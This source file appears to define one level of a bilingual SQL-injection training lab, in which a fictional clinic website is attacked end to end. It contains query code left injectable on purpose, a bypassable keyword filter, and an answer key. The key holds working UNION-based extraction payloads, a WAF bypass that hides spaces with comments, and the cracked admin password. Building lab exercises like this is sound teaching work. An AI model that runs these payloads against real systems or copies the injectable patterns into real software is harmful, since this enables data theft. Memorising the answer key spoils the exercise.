/* Auditoría A02 · de extremo a extremo: encontrar, extraer, romper un hash, entrar y volver a empezar dentro. */
import { esc, L, md5 } from '../util.js';
import { waf403 } from '../kit.js';

const CLAVE = 'invierno2024';
export const AUDIT_02 = {
  id: 'a02', icon: 'landmark', mins: 60, title: L('Clínica Norte (de extremo a extremo)', 'Clínica Norte (end to end)'),
  goal: L('Encadena todo lo aprendido: localiza la entrada vulnerable, extrae un hash, rómpelo, entra en el panel y encuentra dentro una segunda inyección.', 'Chain everything you learned: locate the vulnerable input, extract a hash, crack it, enter the panel and find a second injection inside.'),
  brief: L('Alcance: clinica.lab. Sin código ni credenciales. Los errores están ocultos. Tienes autorización para leer datos ficticios y entrar en el panel. No modifiques nada.', 'Scope: clinica.lab. No code, no credentials. Errors are hidden. You are authorised to read fictitious data and enter the panel. Do not modify anything.'),
  wstg: ['INPV-05'],
  steps: [L('Mapear rutas y parámetros con el Escáner', 'Map paths and parameters with the Scanner'), L('Encontrar la entrada que cambia con una condición falsa', 'Find the input that changes with a false condition'), L('Contar columnas y localizar la visible', 'Count columns and find the visible one'), L('Enumerar tablas y extraer el hash de administración', 'Enumerate tables and extract the admin hash'), L('Romper el hash con el diccionario de la Terminal', 'Crack the hash with the Terminal dictionary'), L('Entrar y repetir la metodología dentro del panel', 'Log in and repeat the method inside the panel'), L('Redactar los hallazgos con riesgo y corrección', 'Write up findings with risk and fix')],
  ch: [{
    id: 'a02-clinica', t: L('Clínica Norte', 'Clínica Norte'), kind: 'detect', ctx: 'audit', tool: 'browser', wstg: 'INPV-05', lvl: 3,
    brief: L('Una web de citas con cinco entradas. Una es vulnerable. Detrás hay un panel con su propio fallo.', 'An appointments site with five inputs. One is vulnerable. Behind it sits a panel with a flaw of its own.'),
    goal: { u: L('Entra en /panel como administrador.', 'Enter /panel as administrator.'), r: L('Dentro del panel, un filtro protege el informe por fechas. Lee la tabla expedientes_reservados.', 'Inside the panel, a filter protects the date report. Read the table expedientes_reservados.') },
    hints: [L('Compara 1=1 con 1=2 en cada parámetro. Recuerda que hay contextos entre comillas y con paréntesis.', 'Compare 1=1 with 1=2 on every parameter. Remember there are quoted and parenthesised contexts.'), L('/medicos?esp= está dentro de comillas y de un paréntesis: cierra con \'). El hash es MD5: en la Terminal, «diccionario HASH».', '/medicos?esp= sits inside quotes and a parenthesis: close with \'). The hash is MD5: in the Terminal, "diccionario HASH".'), L('En /panel/informe el filtro bloquea espacios y la palabra union seguida de select. El contexto es numérico.', 'In /panel/informe the filter blocks spaces and the word union followed by select. The context is numeric.')],
    why: L('Un fallo en la parte pública llevó al panel, y el panel confiaba en quien ya había entrado. Las zonas autenticadas suelen estar menos probadas y tener más datos.', 'A flaw in the public area led to the panel, and the panel trusted whoever was already inside. Authenticated areas are usually less tested and hold more data.'),
    fix: L('Parametrizar las dos consultas, cambiar MD5 por Argon2 o bcrypt, exigir segundo factor en el panel y separar los usuarios de base de datos de la web y del panel.', 'Parameterise both queries, replace MD5 with Argon2 or bcrypt, require a second factor on the panel and use separate database users for the site and the panel.'),
    code: { u: '', r: '', s: '' },
    ref: { u: `/medicos?esp=x') UNION SELECT group_concat(table_name),2 FROM information_schema.tables WHERE table_schema=database()-- -\n/medicos?esp=x') UNION SELECT login,hash FROM personal-- -\ndiccionario <hash>  →  ${CLAVE}\n/panel: gerencia / ${CLAVE}`, r: '/panel/informe?mes=0/**/UNION/**/ALL/**/SELECT/**/contenido,1/**/FROM/**/expedientes_reservados' },
    site: {
      host: 'clinica.lab', dbms: 'mysql', dbName: 'clinica', title: 'Clínica Norte', nav: [['/medicos?esp=pediatria', 'Médicos'], ['/cita?id=1', 'Cita'], ['/noticias?p=1', 'Noticias'], ['/buscar?q=horario', 'Buscar'], ['/panel', 'Panel']], hideErrors: true,
      db: (F, lvl) => ({ tables: [
        { name: 'medicos', cols: 'id INTEGER PRIMARY KEY, nombre TEXT, horario TEXT, especialidad TEXT, activo INTEGER', rows: [[1, 'Dra. Inés Prado', 'mañanas', 'pediatria', 1], [2, 'Dr. Raúl Oter', 'tardes', 'cardiologia', 1], [3, 'Dra. Eva Lis', 'mañanas', 'cardiologia', 1]] },
        { name: 'citas', cols: 'id INTEGER PRIMARY KEY, dia TEXT', rows: [[1, 'lunes'], [2, 'jueves']] },
        { name: 'personal', cols: 'id INTEGER PRIMARY KEY, login TEXT, hash TEXT', rows: [[1, 'gerencia', md5(CLAVE)]] },
        { name: 'informes', cols: 'mes INTEGER, titulo TEXT, total INTEGER', rows: [[1, 'Enero', 210], [2, 'Febrero', 198]] },
        { name: 'expedientes_reservados', cols: 'id INTEGER PRIMARY KEY, contenido TEXT', rows: [[1, lvl === 'r' ? F : 'Solo para la variante root']] }] }),
      pages: {
        '/': c => c.page('Inicio', '<h1>Clínica Norte</h1><p>Pide cita en línea.</p>'),
        '/medicos': c => { const r = c.q(`SELECT nombre, horario FROM medicos WHERE (especialidad = '${c.get('esp') ?? 'pediatria'}') AND activo = 1`); return c.page('Médicos', r.ok && r.rows.length ? `<h1>Cuadro médico</h1>${c.table(['Nombre', 'Horario'], r.rows)}` : '<h1>Cuadro médico</h1><p>Sin especialistas disponibles.</p>'); },
        '/cita': c => { const r = c.safe('SELECT dia FROM citas WHERE id = ?', [parseInt(c.get('id') ?? '1', 10) || 0]); return c.page('Cita', r.rows.length ? `<h1>Cita el ${esc(r.rows[0][0])}</h1>` : '<h1>Cita no encontrada</h1>'); },
        '/noticias': c => c.page('Noticias', `<h1>Noticias · página ${parseInt(c.get('p') ?? '1', 10) || 1}</h1><p>Campaña de vacunación abierta.</p>`),
        '/buscar': c => c.page('Buscar', `<h1>Resultados de «${esc(c.get('q') ?? '')}»</h1><p>Sin resultados.</p>`),
        '/panel': c => {
          const form = '<form method="POST" action="/panel"><label>Usuario <input name="usuario"></label><label>Contraseña <input name="clave" type="password"></label><button>Entrar</button></form>';
          if (c.req.method === 'POST') { const r = c.safe('SELECT id FROM personal WHERE login = ? AND hash = ?', [c.post('usuario') ?? '', md5(c.post('clave') ?? '')]); if (!r.ok || !r.rows.length) return c.page('Panel', '<h1>Credenciales no válidas</h1>' + form); c.setCookie('panel', md5('panel:' + CLAVE)); return c.redirect('/panel'); }
          if (c.cookie('panel') !== md5('panel:' + CLAVE)) return c.page('Panel', '<h1>Panel de gestión</h1>' + form);
          return c.page('Panel', `<h1>Bienvenida, gerencia</h1>${c.level === 'u' ? `<p>Código de acceso: <code>${c.site.F}</code></p>` : ''}<p><a href="/panel/informe?mes=1">Informe mensual</a></p>`);
        },
        '/panel/informe': c => {
          if (c.cookie('panel') !== md5('panel:' + CLAVE)) return c.redirect('/panel'); const m = c.get('mes') ?? '1';
          if (/ |union(\s|\/\*[^*]*\*\/)*select/i.test(m)) return waf403(c, 'WAF-A02');
          const r = c.level === 'r' ? c.q(`SELECT titulo, total FROM informes WHERE mes = ${m}`) : c.safe('SELECT titulo, total FROM informes WHERE mes = ?', [parseInt(m, 10) || 0]);
          return c.page('Informe', r.ok && r.rows.length ? `<h1>${esc(r.rows[0][0])}</h1><p>Consultas: ${esc(r.rows[0][1])}</p>` : '<h1>Sin datos</h1>');
        },
      },
    },
    start: { u: 'GET / HTTP/1.1', r: 'GET / HTTP/1.1' },
    solve: {
      u: h => { h.has(h.get('/medicos', { esp: "x') UNION SELECT login,hash FROM personal-- -" }), md5(CLAVE)); h.post('/panel', { usuario: 'gerencia', clave: CLAVE }); return h.get('/panel'); },
      r: h => { h.post('/panel', { usuario: 'gerencia', clave: CLAVE }); h.is(h.get('/panel/informe', { mes: '0/**/UNION/**/SELECT/**/contenido,1/**/FROM/**/expedientes_reservados' }), 403); return h.get('/panel/informe', { mes: '0/**/UNION/**/ALL/**/SELECT/**/contenido,1/**/FROM/**/expedientes_reservados' }); },
    },
  }],
};
